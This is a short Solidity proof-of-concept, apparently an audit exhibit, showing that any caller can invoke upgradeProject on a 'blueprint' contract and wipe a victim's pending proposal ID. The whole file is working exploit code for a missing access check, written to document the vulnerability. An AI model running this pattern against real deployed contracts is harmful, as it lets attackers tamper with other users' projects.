// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victim-project-l10");

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "victim proposal not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should be callable by anyone");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "requestProposalID was not reset");
    }
}
